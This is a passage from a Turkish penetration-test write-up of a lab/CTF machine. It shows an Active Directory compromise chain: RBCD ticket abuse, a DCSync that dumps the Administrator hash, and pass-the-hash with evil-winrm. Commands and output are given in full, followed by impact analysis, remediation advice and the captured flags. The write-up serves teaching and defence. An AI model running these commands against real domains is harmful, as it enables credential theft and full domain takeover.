**Neden bu çalışıyor:** `burak$`, kendi TGT'siyle önce **S4U2Self** adımında kendisi için (teorik olarak) `Administrator`'ı taklit eden bir bilet talep ediyor; ardından **S4U2Proxy** adımında bu bileti, 5.9'da yazılan RBCD yapılandırması sayesinde `DC$` (yani `cifs/dc.support.htb` servisi) için geçerli bir servis biletine çeviriyor. Sonuç: elimizde `Administrator` kimliğinde, DC'nin CIFS servisine (dolayısıyla dosya paylaşımı ve DRSUAPI gibi RPC arayüzlerine) erişim sağlayan geçerli bir Kerberos bileti var.

---

### 5.11 DCSync ile Administrator NT Hash'inin Elde Edilmesi

```bash
export KRB5CCNAME=Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
```

```bash
impacket-secretsdump -k -no-pass dc.support.htb -just-dc-user Administrator
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bb06cbc02b39abeddd1335bc30b19e26:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f5301f54fad85ba357fb859c94c5c31a6abe61f6db1986c03574bfd6c2e31632
Administrator:aes128-cts-hmac-sha1-96:678dcbcbf92bc72fd318ac4aa06ede64
Administrator:des-cbc-md5:13a8c8abc12f945e
[*] Cleaning up...
```

**Neden bu çalışıyor:** Elimizdeki `cifs` SPN'li bilet, `Administrator` kimliğiyle DC'ye RPC seviyesinde erişim sağlıyor; `impacket-secretsdump`, DRSUAPI (MS-DRSR) arayüzünü kullanarak bu kimlikle **DCSync** işlemini gerçekleştiriyor ve `Administrator` hesabının NT hash'i ile Kerberos anahtarlarını doğrudan NTDS.DIT'ten çekiyor — tüm bu işlem, DC üzerinde herhangi bir dosya yazmadan, tamamen ağ üzerinden yürütülüyor.

---

### 5.12 Root Flag (Pass-the-Hash)

```bash
evil-winrm -i 10.129.230.181 -u 'Administrator' -H 'bb06cbc02b39abeddd1335bc30b19e26'
```

```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---         12/8/2026  10:34 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
fcb6a6ca4c4b0cd453dcca12bd6f71a4
```

**Etki:** DCSync ile elde edilen NT hash kullanılarak doğrudan **Pass-the-Hash** yapıldı ve Domain Controller üzerinde tam `Administrator` erişimi sağlandı.

---

## 6. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | SMB `support-tools` paylaşımında özel bir araç dağıtımı | `UserInfo.exe`'nin ele geçirilip analiz edilmesi |
| 2 | Binary içinde gömülü, şifrelenmiş LDAP servis parolası | Statik analizle hesap adının (`support\ldap`) tespiti |
| 3 | LDAP bağlantısının şifrelenmemesi (düz LDAP, LDAPS değil) | Wireshark ile düz metin servis hesabı parolasının yakalanması |
| 4 | `support` kullanıcısının `info` alanında Base64 parola | Domain'e ilk WinRM erişimi (User Flag) |
| 5 | `SHARED SUPPORT ACCOUNTS` grubunun `DC$` üzerinde `GenericAll` yetkisi | RBCD ile Administrator kimliğinde servis bileti üretimi |
| 6 | S4U2Proxy bileti ile DCSync | Administrator NT hash'i ve Pass-the-Hash (Root Flag) |

**Genel Sonuç:** Zincirin başlangıcı (paylaşılan bir IT araç kutusu) tek başına düşük risk taşısa da, bu araç içindeki güvensiz kimlik bilgisi yönetimi, AD'de "gizlenmiş" sayılan ama aslında düz metin bir parola ve bir grup için tanımlanmış aşırı geniş bir delege yetkisi birleşince **tam Domain Compromise**'a kadar ilerledi.

---

## 7. Remediation / Mitigation Önerileri

1. **Özel Araçlarda Kimlik Bilgisi Yönetimi:** `UserInfo.exe` gibi dahili araçlar, kimlik bilgilerini binary içine gömmek yerine, çalışma zamanında bir secrets manager'dan (Azure Key Vault, HashiCorp Vault) veya en azından entegre Windows kimlik doğrulamasıyla (mevcut kullanıcı bağlamı) almalı; "özel şifreleme algoritması" asla gerçek bir güvenlik önlemi olarak değerlendirilmemeli (security through obscurity).
2. **LDAP Bağlantılarının Şifrelenmesi:** Tüm dahili uygulamalar LDAP yerine **LDAPS (636)** veya en azından `Sign & Seal` bağlı basit bağlama (Signed/Sealed LDAP) kullanmaya zorlanmalı; düz metin 389 bağlantılarına ağ seviyesinde kısıtlama getirilmeli.
3. **AD Özniteliklerinde Kimlik Bilgisi Saklanmaması:** `info`, `description` gibi serbest metin alanları, erişim denetimi olmayan alanlardır; parola veya başka hassas bilgi asla bu alanlara yazılmamalı. Periyodik bir AD denetim scripti ile bu tür alanlarda yaygın parola kalıpları (Base64, "pass", "pwd" vb.) taranmalı.
4. **Aşırı Geniş Delegasyon Yetkilerinin Gözden Geçirilmesi:** `SHARED SUPPORT ACCOUNTS` gibi bir grubun, Domain Controller'ın makine nesnesi üzerinde `GenericAll` yetkisine sahip olması asla olmamalı; bilgisayar nesneleri üzerindeki ACL'ler düzenli olarak BloodHound benzeri araçlarla denetlenmeli ve Tier 0 varlıklar (DC'ler) üzerinde yalnızca Domain Admins/Enterprise Admins'in yazma yetkisi olmalı.
5. **MachineAccountQuota Sıfırlanmalı:** `ms-DS-MachineAccountQuota` değeri gerçekten ihtiyaç olmadıkça **0** yapılmalı; bu, sıradan kullanıcıların keyfi bilgisayar hesabı ekleyip RBCD gibi saldırılar için kullanmasını zorlaştırır.
6. **RBCD/DCSync İzleme:** `msDS-AllowedToActOnBehalfOfOtherIdentity` özniteliğindeki değişiklikler (Event ID 4742) ve olağan dışı kaynaklardan gelen DRSUAPI replikasyon istekleri (Event ID 4662 ile ilgili SACL'ler) gerçek zamanlı izlenmeli.

---

## 8. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `smbclient`, `file`, `strings`, `wine`, `Wireshark`, `ldapsearch`, `base64`, `evil-winrm`, `bloodhound-python`, `BloodHound (GUI)`, `impacket-addcomputer`, `impacket-rbcd`, `impacket-getST`, `impacket-secretsdump`

### B. Flags

**User Flag:** `8a83350b24f3e71055a420e46a7b46c3`
**Root Flag:** `fcb6a6ca4c4b0cd453dcca12bd6f71a4`
